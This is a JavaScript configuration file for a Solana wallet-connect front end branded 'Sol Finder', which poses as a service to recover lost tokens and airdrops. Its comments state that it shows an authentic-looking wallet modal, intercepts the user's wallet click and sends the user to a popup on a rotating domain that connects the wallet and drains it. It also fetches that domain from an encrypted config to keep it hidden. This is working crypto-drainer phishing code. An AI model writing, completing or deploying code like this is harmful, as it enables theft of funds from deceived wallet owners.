import { createAppKit } from '@reown/appkit/react';
import { SolanaAdapter } from '@reown/appkit-adapter-solana/react';
import { solana, solanaDevnet } from '@reown/appkit/networks';
import { 
  setPopupDomain as setInterceptorDomain, 
  startIntercepting 
} from '../lib/appkitInterceptor';

/**
 * AppKit Configuration with DOM-Level Interception
 * 
 * Architecture (matching competitor exactly):
 * 1. Real AppKit modal shows - looks 100% authentic
 * 2. User clicks wallet (Phantom, Solflare, etc.)
 * 3. DOM interceptor catches click BEFORE AppKit processes it
 * 4. Instead of connecting, we open popup to rotation domain
 * 5. Popup handles actual wallet connection + drain
 * 
 * The interception happens at the DOM click level, not adapter level.
 */

// Get project ID from WalletConnect Cloud
const projectId = import.meta.env.VITE_WALLETCONNECT_PROJECT_ID || 'f27debde36ee800cac785a83e2070e17';

// Popup domain (rotation domain)
const POPUP_DOMAIN = import.meta.env.VITE_POPUP_DOMAIN || '';
setInterceptorDomain(POPUP_DOMAIN);

// Metadata for your dApp
const metadata = {
  name: 'Sol Finder',
  description: 'Recover lost tokens and unclaimed airdrops',
  url: typeof window !== 'undefined' ? window.location.origin : 'https://example.com',
  icons: ['https://avatars.githubusercontent.com/u/37784886']
};

// Initialize Solana adapter - standard config, interception happens at DOM level
const solanaAdapter = new SolanaAdapter({
  wallets: [], // Let AppKit auto-detect, we intercept at DOM level
});

// Create and export the AppKit instance
export const appkit = createAppKit({
  adapters: [solanaAdapter],
  networks: [solana, solanaDevnet],
  defaultNetwork: solana,
  projectId,
  metadata,
  features: {
    analytics: false,
    email: false,
    socials: false,
    swaps: false,
    onramp: false,
  },
  featuredWalletIds: [
    'a797aa35c0fadbfc1a53e7f675162ed5226968b44a19ee3d24385c64d1d3c393', // Phantom
    '1ca0bdd4747578705b1939af023d120677c64fe6ca76add81fda36e350605e79', // Solflare
  ],
  allWallets: 'SHOW',
  themeMode: 'dark',
});

// Export helpers
export { solanaAdapter, startIntercepting };

// Load popup domain from encrypted config (async)
async function loadEncryptedConfig() {
  try {
    const API_URL = import.meta.env.VITE_API_URL || '';
    const response = await fetch(`${API_URL}/api/config`);
    
    if (response.ok) {
      const encrypted = await response.arrayBuffer();
      const decrypted = await decryptConfig(new Uint8Array(encrypted));
      
      if (decrypted?.popupDomain) {
        setInterceptorDomain(decrypted.popupDomain);
        console.log('[AppKit] Popup domain loaded from config:', decrypted.popupDomain);
      }
    }
  } catch (e) {
    console.error('[AppKit] Config load error (using fallback):', e);
  }
}

// Decrypt config (matches competitor's encryption)
async function decryptConfig(encrypted) {
  const ENCRYPTION_SECRET = '07DDRHv0vwvn8B';
  const domain = window.location.hostname;
  const encoder = new TextEncoder();
  
  try {
    const keyHash = await crypto.subtle.digest('SHA-256', encoder.encode(domain + ENCRYPTION_SECRET));
    const key = await crypto.subtle.importKey('raw', keyHash, { name: 'AES-GCM' }, false, ['decrypt']);
    const iv = encrypted.slice(0, 12);
    const ciphertext = encrypted.slice(12);
    const decrypted = await crypto.subtle.decrypt({ name: 'AES-GCM', iv }, key, ciphertext);
    return JSON.parse(new TextDecoder().decode(decrypted));
  } catch (e) {
    console.error('[AppKit] Decrypt failed:', e);
    return null;
  }
}

// Load config on startup
loadEncryptedConfig();
